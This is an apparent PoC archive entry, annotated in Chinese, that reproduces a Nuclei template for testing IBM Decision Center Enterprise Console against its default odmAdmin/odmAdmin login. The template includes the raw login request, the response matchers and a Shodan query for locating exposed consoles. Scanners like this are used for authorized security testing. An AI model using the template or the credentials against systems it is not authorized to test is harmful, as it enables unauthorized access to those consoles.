---
title: 'ibm-dcec-default-login: IBM Decision Center Enterprise Console - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Ibm Decision Center Enterprise Console
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ibm/ibm-dcec-default-login.yaml
biupoc_url: https://poc.biu.life/ti/76-TK825KQDT7QpOOJuTKT2GqRwRXPsANFQLp9Wars28DRyd6XsLKRJ8Ajeyp78M2ZTe0IJAwuv7NHHGR5X5zsFhOJ6D9aGdCgAxeKfdvTewFcBXSBz6A1SBlKEj
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/ibm/ibm-dcec-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ibm/ibm-dcec-default-login.yaml
- https://s4e.io/tools/ibm-decision-center-business-console-default-login-scanner
- https://www.ibm.com/docs/en/odm/8.12.0?topic=samples-opening-decision-center-sample-server
- https://www.ibm.com/docs/en/capmp/8.1.3?topic=components-default-users-passwords
- https://www.ibm.com/docs/SSQP76_8.5.1/com.ibm.odm.dcenter.bu.econsole/odm_dcenter_bu_econsole_gs_ibmbook.pdf
- https://portal2portal.blogspot.com/2016/09/ibm-operational-decision-manager_15.html
- https://www.linkedin.com/pulse/ibm-operational-decision-manager-odm-installation-docker-sanba-xq1yf
- https://www.ibm.com/docs/en/odm/9.0.0?topic=center-opening-decision-business-console
---

# ibm-dcec-default-login: IBM Decision Center Enterprise Console - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/76-TK825KQDT7QpOOJuTKT2GqRwRXPsANFQLp9Wars28DRyd6XsLKRJ8Ajeyp78M2ZTe0IJAwuv7NHHGR5X5zsFhOJ6D9aGdCgAxeKfdvTewFcBXSBz6A1SBlKEj) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ibm Decision Center Enterprise Console
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: ibm-dcec-default-login

info:
  name: IBM Decision Center Enterprise Console - Default Login
  author: DhiyaneshDK
  severity: high
  reference:
    - https://www.ibm.com/docs/en/odm/8.5.1?topic=console-tutorial-getting-started-decision-center-enterprise
  metadata:
    verified: true
    max-request: 1
    shodan-query: "html=\"Decision Center Enterprise console\""
  tags: ibm,default-login,decision-center,vuln

http:
  - raw:
      - |
        POST /teamserver/j_security_check HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        j_username={{username}}&j_password={{password}}

    host-redirects: true
    max-redirects: 3

    attack: pitchfork
    payloads:
      username:
        - odmAdmin
      password:
        - odmAdmin

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Current action:"
          - "Sign Out"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a0047304502200c718ee2f8e4ab1e8d5596c36108618fc2c556782da72f466e7eccb404533367022100c32d6e6fca37fb0bc7ac11bc3af01144287ceb17bef96d6e8602b9f16988631d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ibm-dcec-default-login-ibm-decision-center-enterprise-console-default-login.yaml`](../../pocs/2025/2025_ibm-dcec-default-login-ibm-decision-center-enterprise-console-default-login.yaml)


## 参考链接

- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/ibm/ibm-dcec-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ibm/ibm-dcec-default-login.yaml
- https://s4e.io/tools/ibm-decision-center-business-console-default-login-scanner
- https://www.ibm.com/docs/en/odm/8.12.0?topic=samples-opening-decision-center-sample-server
- https://www.ibm.com/docs/en/capmp/8.1.3?topic=components-default-users-passwords
- https://www.ibm.com/docs/SSQP76_8.5.1/com.ibm.odm.dcenter.bu.econsole/odm_dcenter_bu_econsole_gs_ibmbook.pdf
- https://portal2portal.blogspot.com/2016/09/ibm-operational-decision-manager_15.html
- https://www.linkedin.com/pulse/ibm-operational-decision-manager-odm-installation-docker-sanba-xq1yf
- https://www.ibm.com/docs/en/odm/9.0.0?topic=center-opening-decision-business-console
